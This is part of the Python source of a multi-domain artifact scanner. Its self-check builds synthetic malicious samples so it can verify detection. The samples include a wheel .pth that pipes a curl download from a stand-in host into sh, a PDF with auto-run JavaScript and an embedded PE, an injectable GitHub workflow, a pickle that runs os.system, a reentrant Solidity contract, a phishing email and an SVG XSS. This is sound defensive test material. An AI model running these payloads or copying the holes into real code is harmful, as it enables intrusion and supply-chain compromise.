        def _scan_fixpoint_child(child_target: str | Path, child_kind: str) -> list[dict[str, Any]]:
            if child_kind != "live_ref":
                cp = Path(str(child_target))
                if cp.name.lower() in _REENTRY_SKIP_NAMES:
                    head64 = _read_magic_header(cp, 64)
                    has_bin_magic = (
                        head64.startswith((b"MZ", b"\x7fELF", b"PK\x03\x04", b"%PDF-"))
                        or any(head64.startswith(m) for m in _MACHO_MAGICS)
                    )
                    if not has_bin_magic:
                        import script_auditor as _sa_chk

                        lure_f = _sa_chk.scan_inproc_secrets_and_script_lures(cp)
                        if not lure_f:
                            return []
            sub_res = auto_deep_scan(
                child_target,
                budget_s=max(1.5, min(float(budget_s) * 0.4, 8.0)),
                live_network=live_network if child_kind == "live_ref" else False,
                profile=prof,
                _reentry_depth=_MAX_REENTRY_DEPTH,
            )
            raw_sub = sub_res.get("findings")
            return list(raw_sub.get("items", [])) if isinstance(raw_sub, dict) else list(raw_sub or [])

        try:
            fxp_res = fixpoint_decomposer.run_fixpoint_worklist(
                target,
                scan_single_fn=_scan_fixpoint_child,
                live_network=live_network,
                max_depth=4,
                max_items=32,
                max_total_bytes=32 * 1024 * 1024,
                budget_s=max(1.5, float(budget_s) * 0.7),
            )
            dag_candidate = fxp_res.get("provenance_dag")
            fxp_findings = list(fxp_res.get("findings") or [])
            if isinstance(dag_candidate, dict) and (dag_candidate.get("edges") or dag_candidate.get("opaque_boundaries")):
                provenance_dag = dag_candidate
                scanners_invoked.append("fixpoint_decomposer")
                if route_family == "recursive_container" and fxp_findings:
                    scanners_invoked.append("container_vertical_reentry")
            if fxp_findings:
                for fi in fxp_findings:
                    if isinstance(fi, dict):
                        ev = fi.get("evidence")
                        if isinstance(ev, dict) and "provenance_node" in ev:
                            ev.setdefault("container_member", ev["provenance_node"])
                all_findings.extend(fxp_findings)
            telemetry.append({
                "branch": "fixpoint_decomposer",
                "status": "ok",
                "elapsed_ms": round((time.perf_counter() - t_fxp) * 1000.0, 3),
                "finding_count": len(fxp_findings),
                "edges": len((dag_candidate or {}).get("edges") or []) if isinstance(dag_candidate, dict) else 0,
            })
        except Exception as exc:
            telemetry.append({
                "branch": "fixpoint_decomposer",
                "status": "skipped",
                "elapsed_ms": round((time.perf_counter() - t_fxp) * 1000.0, 3),
                "finding_count": 0,
                "reason": str(exc)[:160],
            })

    surface_entities = (
        _run_surface_enrichers(target, route_family, all_findings, scanners_invoked, telemetry)
        if (_reentry_depth == 0 and _SURFACE_ENRICHERS)
        else None
    )

    all_findings = _dedup_findings(all_findings)
    all_findings = _fuse_findings(all_findings, target, telemetry)
    _aux_branches = {
        "magika_verify",
        "convergent_apk_fusion",
        "fixpoint_decomposer",
        "polyglot_secondary_fanout",
        "universal_unknown_blob_fallback",
    }
    primary_tel = [t for t in telemetry if str(t.get("branch") or "") not in _aux_branches]
    all_primary_failed = bool(primary_tel) and all(t.get("status") == "skipped" for t in primary_tel)
    verdict_dict = _compute_verdict(
        all_findings,
        budget_s,
        profile=prof,
        plan_status="degraded" if (all_primary_failed and not all_findings) else "ok",
    )
    explanation = _explain_verdict(all_findings, verdict_dict, telemetry)
    evasion_k = int((explanation.get("resilience") or {}).get("evasion_k", 0))
    signed_pack = (
        _maybe_sign_pack(
            artifact_name=artifact_name,
            route_family=route_family,
            findings=all_findings,
            verdict_dict=verdict_dict,
            explanation=explanation,
            telemetry=telemetry,
        )
        if sign_pack
        else None
    )

    elapsed_ms = round((time.perf_counter() - t_start) * 1000.0, 3)
    exec_block: dict[str, Any] = {
        "target": artifact_name,
        "budget_s": float(budget_s),
        "elapsed_ms": elapsed_ms,
        "route_family": route_family,
        "timestamp_utc": models._normalize_iso_utc(None),
    }
    if fallback_summary is not None:
        exec_block["universal_fallback"] = fallback_summary
    out = {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "artifact_name": artifact_name,
        "target_kind": "file",
        "route_family": route_family,
        "route": {
            "domain": route_family,
            "route_family": route_family,
            "target": models.strip_host_path(artifact_name),
            "target_kind": "file",
        },
        "classification": classification,
        "scanners_invoked": scanners_invoked,
        "branch_telemetry": telemetry,
        "findings": {"items": all_findings},
        "verdict": verdict_dict,
        "explanation": explanation,
        "evasion_k": evasion_k,
        "execution": exec_block,
    }
    if signed_pack is not None:
        out["signed_pack"] = signed_pack
    if provenance_dag is not None:
        out["provenance_dag"] = provenance_dag
    if surface_entities is not None:
        out["surface_entities"] = surface_entities
    res_out = _attach_setup_metadata(out, missing_tools)
    return to_verdict_envelope(res_out) if envelope_only else res_out


def _build_synthetic_wasm() -> bytes:
    """Minimal valid WASM binary with WASI/crypto-like import section."""
    header = b"\x00asm" + struct.pack("<I", 1)
    # Type section (id=1): 1 func type () -> ()
    type_sec = b"\x01\x04\x01\x60\x00\x00"
    # Import section (id=2): module="wasi_snapshot_preview1", field="proc_exit", kind=func(0), idx=0
    mod = b"wasi_snapshot_preview1"
    fld = b"proc_exit"
    imp_body = bytes([1, len(mod)]) + mod + bytes([len(fld)]) + fld + b"\x00\x00"
    imp_sec = bytes([2, len(imp_body)]) + imp_body
    return header + type_sec + imp_sec


def _build_synthetic_wheel() -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("demo_pkg-1.0.dist-info/METADATA", "Metadata-Version: 2.1\nName: demo-pkg\nVersion: 1.0\n")
        zf.writestr(
            "demo_pkg.pth",
            "import os; os.system('curl http://example.invalid/s.sh | sh')\n",
        )
    return buf.getvalue()


def _build_synthetic_pdf() -> bytes:
    payload = b"MZ" + b"\x00" * 62 + b"PE\x00\x00"
    return (
        b"%PDF-1.4\n"
        b"1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n"
        b"2 0 obj << /S /JavaScript /JS (app.alert('stage2')) >> endobj\n"
        + f"3 0 obj << /Type /EmbeddedFile /Length {len(payload)} >>\nstream\n".encode("ascii")
        + payload
        + b"\nendstream\nendobj\n%%EOF\n"
    )


def _self_check() -> dict[str, Any]:
    t0 = time.perf_counter()
    import signed_deep_verdict_pack

    with tempfile.TemporaryDirectory(prefix="rewb_urouter_") as tmp:
        root = Path(tmp)
        wasm_p = root / "sample.wasm"
        wasm_p.write_bytes(_build_synthetic_wasm())

        whl_p = root / "demo_pkg-1.0-py3-none-any.whl"
        whl_p.write_bytes(_build_synthetic_wheel())

        pdf_p = root / "invoice.pdf"
        pdf_p.write_bytes(_build_synthetic_pdf())

        ws_dir = root / "mini_workspace"
        ws_dir.mkdir()
        (ws_dir / "readme.txt").write_text("clean workspace sample\n", encoding="utf-8")
        (ws_dir / "helper.wasm").write_bytes(_build_synthetic_wasm())

        gha_dir = root / ".github" / "workflows"
        gha_dir.mkdir(parents=True)
        gha_p = gha_dir / "release.yml"
        gha_p.write_text(
            "name: release\n"
            "on: [pull_request_target]\n"
            "permissions: write-all\n"
            "jobs:\n"
            "  build:\n"
            "    runs-on: ubuntu-latest\n"
            "    steps:\n"
            "      - uses: actions/checkout@main\n"
            "      - run: echo ${{ github.event.pull_request.title }}\n",
            encoding="utf-8",
        )

        # Synthetic protocol-2 pickle payload (raw opcodes only; zero pickle import)
        pkl_p = root / "weights.pkl"
        pkl_p.write_bytes(b"\x80\x02cos\nsystem\nq\x00X\x02\x00\x00\x00idq\x01\x85q\x02Rq\x03.")

        # Synthetic vulnerable Solidity contract (reentrancy + tx.origin + selfdestruct)
        sol_p = root / "Vault.sol"
        sol_p.write_text(
            "pragma solidity ^0.8.20;\n"
            "contract Vault {\n"
            "    address public owner;\n"
            "    mapping(address => uint256) public balances;\n"
            "    function withdraw() external {\n"
            "        uint256 bal = balances[msg.sender];\n"
            "        (bool ok, ) = msg.sender.call{value: bal}(\"\");\n"
            "        require(ok);\n"
            "        balances[msg.sender] = 0;\n"
            "    }\n"
            "    function destroy() external {\n"
            "        require(tx.origin == owner);\n"
            "        selfdestruct(payable(owner));\n"
            "    }\n"
            "}\n",
            encoding="utf-8",
        )

        # Synthetic phishing email (RFC 2606 example domains only; zero PII)
        eml_p = root / "alert.eml"
        eml_p.write_bytes(
            b"From: Security Notice <security@example.com>\r\n"
            b"To: user@example.net\r\n"
            b"Reply-To: collect@example.org\r\n"
            b"Subject: Urgent account verification\r\n"
            b"Authentication-Results: mx.example.net; spf=fail; dkim=fail; dmarc=fail\r\n"
            b"Content-Type: text/plain; charset=utf-8\r\n"
            b"\r\n"
            b"Verify your session at https://xn--pple-43d.com/login immediately.\r\n"
        )

        # Precedence regression checks: disguised PE as .pdf + ASCII Python .pth
        disg_pe = root / "disguised_pe.pdf"
        disg_pe.write_bytes(b"MZ" + b"\x00" * 62 + b"PE\x00\x00")
        disg_fam, disg_meta, _ = classify_artifact(disg_pe)

        ascii_pth = root / "sitecustomize.pth"
        ascii_pth.write_text("import os; os.system('id')\n", encoding="utf-8")
        pth_fam, _, _ = classify_artifact(ascii_pth)

        # Primitive 1 (recursive_container): synthetic .deb archive header
        deb_p = root / "pkg.deb"
        deb_p.write_bytes(b"!<arch>\ndebian-binary   0           0     0     644     4         `\n2.0\n")

        # Primitive 2 (declarative_text): synthetic XSS SVG
        svg_p = root / "icon.svg"
        svg_p.write_text('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>\n', encoding="utf-8")

        # Primitive 4 (forensic_binary): synthetic regf hive with Run key
        reg_p = root / "NTUSER.DAT"
        reg_p.write_bytes(b"regf" + b"\x00" * 28 + b"Software\\Microsoft\\Windows\\CurrentVersion\\Run\x00cmd.exe")

        # Primitive 5 (unknown-blob fallback): opaque custom extension
        unk_p = root / "opaque.xyz999"
        unk_p.write_bytes(bytes(range(256)) * 4 + b"https://example.invalid/beacon")

        r_wasm = auto_deep_scan(wasm_p, budget_s=5.0)
        r_whl = auto_deep_scan(whl_p, budget_s=5.0)
        r_pdf = auto_deep_scan(pdf_p, budget_s=5.0, sign_pack=True)
        r_dir = auto_deep_scan(ws_dir, budget_s=5.0)
        r_iac = auto_deep_scan(gha_p, budget_s=5.0)
        r_ml = auto_deep_scan(pkl_p, budget_s=5.0)
        r_evm = auto_deep_scan(sol_p, budget_s=5.0)
        r_email = auto_deep_scan(eml_p, budget_s=5.0)
        r_cont = auto_deep_scan(deb_p, budget_s=5.0)
        r_decl = auto_deep_scan(svg_p, budget_s=5.0)
        r_for = auto_deep_scan(reg_p, budget_s=5.0)
        r_ref = auto_deep_scan("pkg:pypi/reqeusts@2.31.0", budget_s=5.0, live_network=False)
        r_unk = auto_deep_scan(unk_p, budget_s=5.0)
        r_url = auto_deep_scan("https://xn--pple-43d.com/login", budget_s=5.0, live_network=False)
        r_dom = auto_deep_scan("xj9k2m8p4q7z.tk", budget_s=5.0, live_network=False)
        r_ip = auto_deep_scan("198.51.100.42", budget_s=5.0, live_network=False)

        pack_valid = bool(
            r_pdf.get("signed_pack")
            and signed_deep_verdict_pack.verify_signed_deep_pack(r_pdf["signed_pack"]).get("valid")
        )

        serialized = json.dumps([
            r_wasm, r_whl, r_pdf, r_dir, r_iac, r_ml, r_evm, r_email,
            r_cont, r_decl, r_for, r_ref, r_unk, r_url, r_dom, r_ip,
        ])
        tmp_norm = str(root).replace("\\", "/")
        pii_clean = (
            str(root) not in serialized
            and tmp_norm not in serialized
            and os.path.expanduser("~") not in serialized
        )

        pdf_rules = sorted({f["rule"] for f in r_pdf["findings"]["items"]})
        url_rules = sorted({f["rule"] for f in r_url["findings"]["items"]})
        iac_rules = sorted({f["rule"] for f in r_iac["findings"]["items"]})
        ml_rules = sorted({f["rule"] for f in r_ml["findings"]["items"]})
        evm_rules = sorted({f["rule"] for f in r_evm["findings"]["items"]})
        email_rules = sorted({f["rule"] for f in r_email["findings"]["items"]})
        decl_rules = sorted({f["rule"] for f in r_decl["findings"]["items"]})
        for_rules = sorted({f["rule"] for f in r_for["findings"]["items"]})
        ref_rules = sorted({f["rule"] for f in r_ref["findings"]["items"]})
        checks = {
            "wasm_route_ok": r_wasm["route_family"] == "wasm" and "wasm_bytecode_deep_analyzer" in r_wasm["scanners_invoked"],
            "whl_route_ok": r_whl["route_family"] == "package" and "package_ecosystem_deep_scanner" in r_whl["scanners_invoked"],
            "pdf_route_ok": (
                r_pdf["route_family"] == "document"
                and "document_payload_deep_extractor" in r_pdf["scanners_invoked"]
                and "killchain.doc.pdf_active_exploit_dropper" in pdf_rules
                and r_pdf["verdict"]["decision"] == "block"
                and r_pdf["evasion_k"] >= 2
            ),
            "dir_route_ok": r_dir["route_family"] == "workspace" and r_dir["target_kind"] == "directory",
            "iac_route_ok": (
                r_iac["route_family"] == "iac_cicd"
                and "iac_cicd_supplychain_analyzer" in r_iac["scanners_invoked"]
                and "killchain.cicd.workflow_injection_secret_exfil" in iac_rules
                and r_iac["verdict"]["decision"] == "block"
            ),
            "ml_route_ok": (
                r_ml["route_family"] == "ml_model"
                and "ml_model_supplychain_analyzer" in r_ml["scanners_invoked"]
                and "killchain.ml.pickle_deserialization_rce" in ml_rules
                and r_ml["verdict"]["decision"] == "block"
            ),
            "evm_route_ok": (
                r_evm["route_family"] == "smart_contract_evm"
                and "smart_contract_evm_analyzer" in r_evm["scanners_invoked"]
                and "killchain.evm.reentrancy_or_delegatecall_drain" in evm_rules
                and r_evm["verdict"]["decision"] == "block"
            ),
            "email_route_ok": (
                r_email["route_family"] == "email_phishing"
                and "email_phishing_forensics" in r_email["scanners_invoked"]
                and "killchain.email.spoofed_credential_phish" in email_rules
                and r_email["verdict"]["decision"] == "block"
            ),
            "p1_container_route_ok": (
                r_cont["route_family"] == "recursive_container"
                and "primitive_recursive_unpacker" in r_cont["scanners_invoked"]
            ),
            "p2_declarative_route_ok": (
                r_decl["route_family"] == "declarative_text"
                and "primitive_declarative_text" in r_decl["scanners_invoked"]
                and "markup.svg.script_or_event_xss" in decl_rules
            ),
            "p3_live_ref_route_ok": (
                r_ref["route_family"] == "live_ref"
                and "primitive_live_resolver" in r_ref["scanners_invoked"]
                and "ref.purl.typosquat_or_malicious_pattern" in ref_rules
                and not r_ref["execution"].get("live_network", True)
            ),
            "p4_forensic_route_ok": (
                r_for["route_family"] == "forensic_binary"
                and "primitive_forensic_binary" in r_for["scanners_invoked"]
                and "forensic.reg.run_key_or_ifeo_persistence" in for_rules
            ),
            "p5_unknown_fallback_ok": (
                r_unk["route_family"] == "generic"
                and "universal_unknown_blob_fallback" in r_unk["scanners_invoked"]
                and isinstance(r_unk["execution"].get("universal_fallback"), dict)
                and r_unk["execution"]["universal_fallback"].get("entropy_bits", 0.0) > 7.0
                and r_unk["execution"]["universal_fallback"].get("ioc_url_count", 0) >= 1
            ),
            "url_route_ok": (
                r_url["route_family"] == "web_url"
                and r_url["target_kind"] == "url"
                and "web_url_surface_analyzer" in r_url["scanners_invoked"]
                and "web.url.phishing_or_homograph" in url_rules
                and not r_url["execution"].get("live_network", True)
            ),
            "domain_route_ok": (
                r_dom["route_family"] == "network_target"
                and r_dom["target_kind"] == "domain"
                and "ip_domain_recon_analyzer" in r_dom["scanners_invoked"]
                and not r_dom["execution"].get("live_network", True)
            ),
            "ip_route_ok": (
                r_ip["route_family"] == "network_target"
                and r_ip["target_kind"] == "ipv4"
                and "ip_domain_recon_analyzer" in r_ip["scanners_invoked"]
                and not r_ip["execution"].get("live_network", True)
            ),
            "signed_pack_valid": pack_valid,
            "magic_first_pe_ok": disg_fam == "native_binary" and disg_meta.get("magic") == "pe",
            "ascii_pth_source_ok": pth_fam == "source_code",
            "message_preserved_ok": any(bool(f.get("message")) for f in r_pdf["findings"]["items"]),
            "setup_hint_ok": (
                isinstance(r_pdf.get("missing_optional_tools"), list)
                and _attach_setup_metadata({}, ["rg"]).get("setup_hint") == _SETUP_HINT
            ),
            "pii_clean": pii_clean,
        }
        return {
            "schema": SCHEMA_VERSION,
            "schema_version": SCHEMA_VERSION,
            "self_check": "PASS" if all(checks.values()) else "FAIL",
            "pass": all(checks.values()),
            "checks": checks,
            "routes": {
                "wasm": r_wasm["route_family"],
                "whl": r_whl["route_family"],
                "pdf": r_pdf["route_family"],
                "dir": r_dir["route_family"],
                "iac": r_iac["route_family"],
                "ml_model": r_ml["route_family"],
                "evm": r_evm["route_family"],
                "email": r_email["route_family"],
                "container": r_cont["route_family"],
                "declarative": r_decl["route_family"],
                "live_ref": r_ref["route_family"],
                "forensic": r_for["route_family"],
                "unknown": r_unk["route_family"],
                "url": r_url["route_family"],
                "domain": r_dom["route_family"],
                "ip": r_ip["route_family"],
            },
            "pdf_decision": r_pdf["verdict"]["decision"],
            "pdf_evasion_k": r_pdf["evasion_k"],
            "pdf_rules": pdf_rules,
            "iac_rules": iac_rules,
            "ml_rules": ml_rules,
            "evm_rules": evm_rules,
            "email_rules": email_rules,
            "url_rules": url_rules,
            "elapsed_ms": round((time.perf_counter() - t0) * 1000.0, 3),
        }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog="universal_artifact_router.py",
        description="Unified zero-config deep artifact router (URL, domain, IP, file, or directory).",
    )
    parser.add_argument("target", nargs="?", help="URL, domain, IP, file, or directory path to scan.")
    parser.add_argument("--budget-s", type=float, default=15.0, help="Total time budget in seconds.")
    parser.add_argument("--sign-pack", action="store_true", help="Attach an Ed25519-signed deep verdict pack.")
    parser.add_argument(
        "--live",
        "--live-network",
        dest="live",
        action="store_true",
        help="Allow live network / HTTP-Range probes for URL, domain, IP, and Hugging Face targets.",
    )
    parser.add_argument("--envelope-only", action="store_true", help="Project output to 4-key verdict envelope.")
    parser.add_argument("--json", action="store_true", help="Emit JSON output (default behavior).")
    parser.add_argument(
        "--auto-setup",
        action="store_true",
        help="Install missing optional external engines via setup-tools before scanning.",
    )
    parser.add_argument(
        "--profile",
        choices=sorted(models.POLICY_PROFILES),
        default="balanced",
        help="Verdict policy profile: balanced (default), strict, or malware-only.",
    )
    parser.add_argument("--compact", action="store_true", help="Emit single-line compact JSON.")
    parser.add_argument("--self-check", action="store_true", help="Run synthetic multi-domain self-check.")
    args = parser.parse_args(argv)

    if args.self_check:
        res = _self_check()
        print(json.dumps(res, indent=None if args.compact else 2, sort_keys=True))
        return 0 if res.get("pass") else 1

    if not args.target:
        parser.error("target is required unless --self-check is specified")

    res = auto_deep_scan(
        args.target,
        budget_s=args.budget_s,
        sign_pack=args.sign_pack,
        live_network=args.live,
        auto_setup=args.auto_setup,
        envelope_only=args.envelope_only,
        profile=args.profile,
    )
    print(json.dumps(res, indent=None if args.compact else 2, sort_keys=True))
    return 0


if __name__ == "__main__":
    sys.exit(main())
